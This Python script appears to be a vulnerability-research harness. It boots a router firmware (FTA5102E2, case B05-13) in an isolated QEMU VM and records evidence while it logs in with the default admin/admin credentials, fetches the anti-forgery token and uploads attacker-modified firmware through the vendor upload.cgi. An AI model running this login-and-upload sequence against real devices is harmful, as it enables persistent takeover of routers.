#!/usr/bin/env python3
"""Drive the FTA5102E2 (B05-13) lab VM and record real evidence.

One QEMU VM (Malta, Debian 4.19 kernel, vendor rootfs as initramfs, volatile NVRAM
shim, no MTD). After boot it:
  A. runs the vendor updater `mtd_op -w -t firmware` from the guest shell on the
     unmodified vendor image and on the attacker-modified image (/lab/poc_fw.bin),
  B. logs in to the vendor GoAhead web UI with the factory default admin/admin,
  C. uploads the attacker-modified image through /cgi-bin/upload.cgi.

usage: run_poc.py <workdir> <outdir> [--skip-web] [--skip-serial]
Everything written goes to <outdir>. The VM is always terminated at the end.
"""
import hashlib, http.client, os, re, shlex, socket, subprocess as sp, sys, threading, time, urllib.parse
from pathlib import Path

W = Path(sys.argv[1]).resolve()
OUT = Path(sys.argv[2]).resolve()
OUT.mkdir(parents=True, exist_ok=True)
SKIP_WEB = '--skip-web' in sys.argv
SKIP_SERIAL = '--skip-serial' in sys.argv
# --initrd <cpio.gz> --probe-only : boot another rootfs (e.g. the attacker-modified one) and just
# record its console until the web server answers (persistence check of the planted rcS line).
INITRD = W / 'rootfs.cpio.gz'
if '--initrd' in sys.argv:
    INITRD = Path(sys.argv[sys.argv.index('--initrd') + 1]).resolve()
PROBE_ONLY = '--probe-only' in sys.argv
LOG = open(OUT / 'driver.log', 'a', buffering=1)
T0 = time.monotonic()
proc = None

def log(*a):
    LOG.write('%7.1fs %s\n' % (time.monotonic() - T0, ' '.join(str(x) for x in a)))

def free_port():
    s = socket.socket(); s.bind(('127.0.0.1', 0)); p = s.getsockname()[1]; s.close(); return p

class Serial:
    """Command channel = the firmware's own `ttyS1::respawn:/bin/sh` (inittab)."""
    def __init__(self, path):
        self.buf = b''; self.lock = threading.Lock(); self.mark = 0
        self.s = socket.socket(socket.AF_UNIX)
        for _ in range(300):
            try:
                self.s.connect(str(path)); break
            except (ConnectionRefusedError, FileNotFoundError):
                time.sleep(.1)
        self.f = open(OUT / 'ttyS1.log', 'ab', buffering=0)
        threading.Thread(target=self._reader, daemon=True).start()

    def _reader(self):
        while True:
            try:
                d = self.s.recv(4096)
            except OSError:
                break
            if not d:
                break
            with self.lock:
                self.buf += d
            self.f.write(d)

    def sh(self, cmd, timeout=120):
        """Run one short command; wait for the `__RC<n>=<digits>` marker (the tty echo
        shows the unexpanded `$?`, so it cannot match)."""
        self.mark += 1; m = self.mark
        with self.lock:
            start = len(self.buf)
        self.s.sendall(('%s; echo "__RC%d=$?"\n' % (cmd, m)).encode())
        pat = re.compile(('__RC%d=(\\d+)' % m).encode())
        mm = None; end = time.monotonic() + timeout
        while time.monotonic() < end:
            if proc is not None and proc.poll() is not None:
                break
            with self.lock:
                mm = pat.search(self.buf, start)
                if mm:
                    break
            time.sleep(.2)
        with self.lock:
            out = self.buf[start:mm.end() if mm else len(self.buf)]
            if mm:
                self.buf = self.buf[mm.end():]
        text = out.decode('utf-8', 'replace').replace('\r', '')
        rc = int(mm.group(1)) if mm else None
        log('serial rc=%s cmd=%r' % (rc, cmd))
        return rc, text

class Http:
    def __init__(self, port):
        self.port = port; self.n = 0; self.cookie = ''

    def req(self, method, path, body=None, headers=None, name='x', keep=False):
        self.n += 1
        h = {'Host': '192.168.1.1', 'Connection': 'close'}
        if self.cookie:
            h['Cookie'] = self.cookie
        if headers:
            h.update(headers)
        c = http.client.HTTPConnection('127.0.0.1', self.port, timeout=40)
        try:
            c.request(method, path, body=body, headers=h)
            r = c.getresponse(); data = r.read()
            hdrs = r.getheaders(); status, reason, ver = r.status, r.reason, r.version
        finally:
            c.close()
        for k, v in hdrs:
            if k.lower() == 'set-cookie':
                self.cookie = v.split(';')[0]
                h['Cookie'] = self.cookie
        req = ('%s %s HTTP/1.1\r\n' % (method, path) + ''.join('%s: %s\r\n' % kv for kv in h.items()) + '\r\n').encode()
        bnote = b''
        if body is not None:
            if len(body) <= 8192 and not keep:
                req += body
            else:
                bnote = ('\n[request body: %d bytes, sha256 %s]' % (len(body), hashlib.sha256(body).hexdigest())).encode()
        resp = ('HTTP/%.1f %d %s\r\n' % (ver / 10, status, reason) + ''.join('%s: %s\r\n' % kv for kv in hdrs) + '\r\n').encode() + data
        (OUT / ('http_%02d_%s.req.txt' % (self.n, name))).write_bytes(req + bnote)
        (OUT / ('http_%02d_%s.resp.raw' % (self.n, name))).write_bytes(resp)
        log('http #%d %s %s -> %d %s, %d body bytes, cookie=%r' % (self.n, method, path, status, reason, len(data), self.cookie))
        return status, dict(hdrs), data

def wait_http(hp, budget):
    end = time.monotonic() + budget
    while time.monotonic() < end:
        if proc.poll() is not None:
            return False
        try:
            st, _, _ = hp.req('GET', '/', name='ready')
            if st == 302:
                return True
        except (OSError, http.client.HTTPException) as e:
            log('http not ready: %r' % (e,))
        time.sleep(3)
    return False

def main():
    global proc
    port = free_port()
    sock = W / 'ttyS1.sock'
    if sock.exists():
        sock.unlink()
    argv = ['/usr/bin/qemu-system-mipsel', '-name', 'B05-13-poc', '-M', 'malta', '-cpu', '24Kf', '-accel', 'tcg',
            '-m', '256', '-smp', '1', '-display', 'none', '-monitor', 'none', '-no-reboot',
            '-kernel', os.path.expanduser('~/datasets/kernels/vmlinux-4.19.0-21-4kc-malta'),
            '-initrd', str(INITRD),
            '-append', 'console=ttyS0,115200 rdinit=/lab/boot loglevel=7 panic=-1',
            '-nic', 'user,model=pcnet,restrict=on,net=192.168.1.0/24,host=192.168.1.2,hostfwd=tcp:127.0.0.1:%d-192.168.1.1:80' % port,
            '-serial', 'file:' + str(OUT / 'console.log'),
            '-chardev', 'socket,id=ser1,path=%s,server=on,wait=off' % sock, '-serial', 'chardev:ser1']
    if (W / 'img').is_dir():                      # record which PoC images this run used
        (OUT / 'images.sha256').write_text(''.join('%s  %s\n' % (hashlib.sha256(f.read_bytes()).hexdigest(), f.name)
                                                   for f in sorted((W / 'img').glob('*.bin'))))
    log('QEMU:', shlex.join(argv))
    err = open(OUT / 'qemu-stderr.log', 'wb')
    proc = sp.Popen(argv, stdin=sp.DEVNULL, stdout=err, stderr=err)
    log('QEMU pid', proc.pid)
    try:
        hp = Http(port)
        ready = wait_http(hp, 400)
        log('HTTP ready:', ready)
        ser = Serial(sock)
        if PROBE_ONLY:
            time.sleep(15)
            return
        rc, out = ser.sh('uptime; ls -l /lab/*.bin; md5sum /lab/*.bin 2>&1')
        print('--- [guest] images in the VM ---\n' + out)
        (OUT / 'guest_images.txt').write_text(out)
        if not SKIP_SERIAL:
            rc, out = ser.sh('cat /proc/mtd 2>&1; ls /dev/mtd* 2>&1 | head -2')
            print('--- [guest] MTD availability in the lab VM ---\n' + out)
            (OUT / 'guest_mtd.txt').write_text(out)
            rc, out = ser.sh('echo "has_check_sum=[$(nvram_get 2860 has_check_sum)] has_image_signing=[$(nvram_get 2860 has_image_signing)] hw_device=[$(nvram_get 2860 hw_device)] WebInit=[$(nvram_get 2860 WebInit)]"')
            print('--- [guest] runtime config keys read by mtd_op ---\n' + out)
            (OUT / 'guest_keys.txt').write_text(out)
            for tag, f in (('poc', '/lab/poc_fw.bin'), ('poc_nocrc', '/lab/poc_fw_nocrc.bin'), ('orig', '/lab/orig_fw.bin')):
                rc, out = ser.sh('mtd_op -w -t firmware -f %s >/tmp/mtd_%s.log 2>&1; echo "mtd_op exit=$?"; cat /tmp/mtd_%s.log; '
                                 'echo "upgrade_result=[$(nvram_get 2860 upgrade_result)] upgrade_status=[$(nvram_get 2860 upgrade_status)]"; '
                                 'echo "files: $(ls /tmp /var/run /var 2>/dev/null | tr "\\n" " ")"' % (f, tag, tag), timeout=240)
                print('--- [guest] vendor updater `mtd_op -w -t firmware -f %s` ---\n%s\n' % (f, out))
                (OUT / ('mtd_op_%s.txt' % tag)).write_text(out)
                if proc.poll() is not None:
                    log('VM exited during mtd_op', tag)
                    break
        if not SKIP_WEB and proc.poll() is None:
            try:
                web(hp, ser)
            except Exception as e:
                log('web stage error: %r' % (e,))
                print('--- [host] web stage error: %r' % (e,))
    finally:
        if proc.poll() is None:
            proc.terminate()
            try:
                proc.wait(10)
            except sp.TimeoutExpired:
                proc.kill(); proc.wait()
        err.close()
        log('QEMU pid %d reaped rc=%s' % (proc.pid, proc.returncode))
        left = sp.run(['pgrep', '-a', 'qemu-system'], capture_output=True, text=True).stdout
        own = [l for l in left.splitlines() if 'B05-13' in l]
        log('qemu-system processes with B05-13 left: %d' % len(own))

def raw_upload(hp, body, boundary, tag):
    """The answer of upload.cgi is not a well-formed HTTP header block (http.client raised
    "got more than 100 headers"), so send the request over a plain socket and keep the raw bytes."""
    hp.n += 1
    head = ('POST /cgi-bin/upload.cgi HTTP/1.1\r\nHost: 192.168.1.1\r\nCookie: %s\r\n'
            'Content-Type: multipart/form-data; boundary=%s\r\nContent-Length: %d\r\nConnection: close\r\n\r\n'
            % (hp.cookie, boundary, len(body))).encode()
    s = socket.create_connection(('127.0.0.1', hp.port), timeout=180)
    s.settimeout(90)
    t0 = time.monotonic()
    s.sendall(head)
    for i in range(0, len(body), 65536):
        s.sendall(body[i:i + 65536])
    chunks = []
    while sum(map(len, chunks)) < 4_000_000:
        try:
            d = s.recv(65536)
        except socket.timeout:
            chunks.append(b'\r\n[driver: %d s without further data]\r\n' % (time.monotonic() - t0))
            break
        if not d:
            break
        chunks.append(d)
    s.close()
    data = b''.join(chunks)
    (OUT / ('http_%02d_upload_%s.req.txt' % (hp.n, tag))).write_bytes(head + (
        '\n[request body: %d bytes, sha256 %s]' % (len(body), hashlib.sha256(body).hexdigest())).encode())
    (OUT / ('http_%02d_upload_%s.resp.raw' % (hp.n, tag))).write_bytes(data)
    log('http #%d POST /cgi-bin/upload.cgi (%s) -> %d raw response bytes in %.1fs' % (hp.n, tag, len(data), time.monotonic() - t0))
    return data

def upload(hp, ser, image, tag):
    """Log in with the factory default admin/admin, fetch the upgrade page (new CheckString)
    and POST the image through the vendor /cgi-bin/upload.cgi."""
    poc = (W / 'img' / image).read_bytes()
    st, _, b = hp.req('GET', '/index.asp', name='%s_login_page' % tag)
    m1 = re.search(rb'name="CheckString"[^>]*value="([^"]*)"', b)
    m2 = re.search(rb'name="TimeString"[^>]*value="([^"]*)"', b)
    form = {'CheckString': m1.group(1).decode() if m1 else '', 'TimeString': m2.group(1).decode() if m2 else '',
            'user_name': 'admin', 'password': 'admin'}
    st, h, b = hp.req('POST', '/goform/websLogin', urllib.parse.urlencode(form).encode(),
                      {'Content-Type': 'application/x-www-form-urlencoded'}, name='%s_login_admin_admin' % tag)
    st, h, b = hp.req('GET', '/adm/Admin_Frimware_Upgrade.asp', name='%s_upgrade_page' % tag)
    m = re.search(rb'action="/cgi-bin/upload.cgi".*?name="CheckString"[^>]*value="([^"]*)"', b, re.S)
    cs = m.group(1).decode() if m else ''
    bnd = '----PoCB0513'
    head = ('--%s\r\nContent-Disposition: form-data; name="CheckString"\r\n\r\n%s\r\n'
            '--%s\r\nContent-Disposition: form-data; name="Software_Upgrade_File"; filename="%s"\r\n'
            'Content-Type: application/octet-stream\r\n\r\n' % (bnd, cs, bnd, image)).encode()
    body = head + poc + ('\r\n--%s--\r\n' % bnd).encode()
    data = raw_upload(hp, body, bnd, tag)
    lines = [l for l in data.replace(b'\r', b'').split(b'\n') if b'ralink_init' not in l and l.strip()]
    print('--- [host] upload.cgi answer for %s (status line + non-default-loader lines) ---\n%s\n'
          % (image, b'\n'.join(lines[:14]).decode('utf-8', 'replace')))
    time.sleep(20)
    rc, out = ser.sh('ls -l /var/cgi* /tmp/*.bin 2>&1 | grep -v "No such"; echo "upgrade_result=[$(nvram_get 2860 upgrade_result)] upgrade_status=[$(nvram_get 2860 upgrade_status)]"')
    print('--- [guest] after the upload of %s ---\n%s\n' % (image, out))
    (OUT / ('guest_after_upload_%s.txt' % tag)).write_text(out)

def web(hp, ser):
    st, _, b = hp.req('GET', '/adm/Admin_Frimware_Upgrade.asp', name='unauth_upgrade_page')
    upload(hp, ser, 'poc_fw.bin', 'restamped')
    upload(hp, ser, 'poc_fw_nocrc.bin', 'nocrc')

if __name__ == '__main__':
    main()
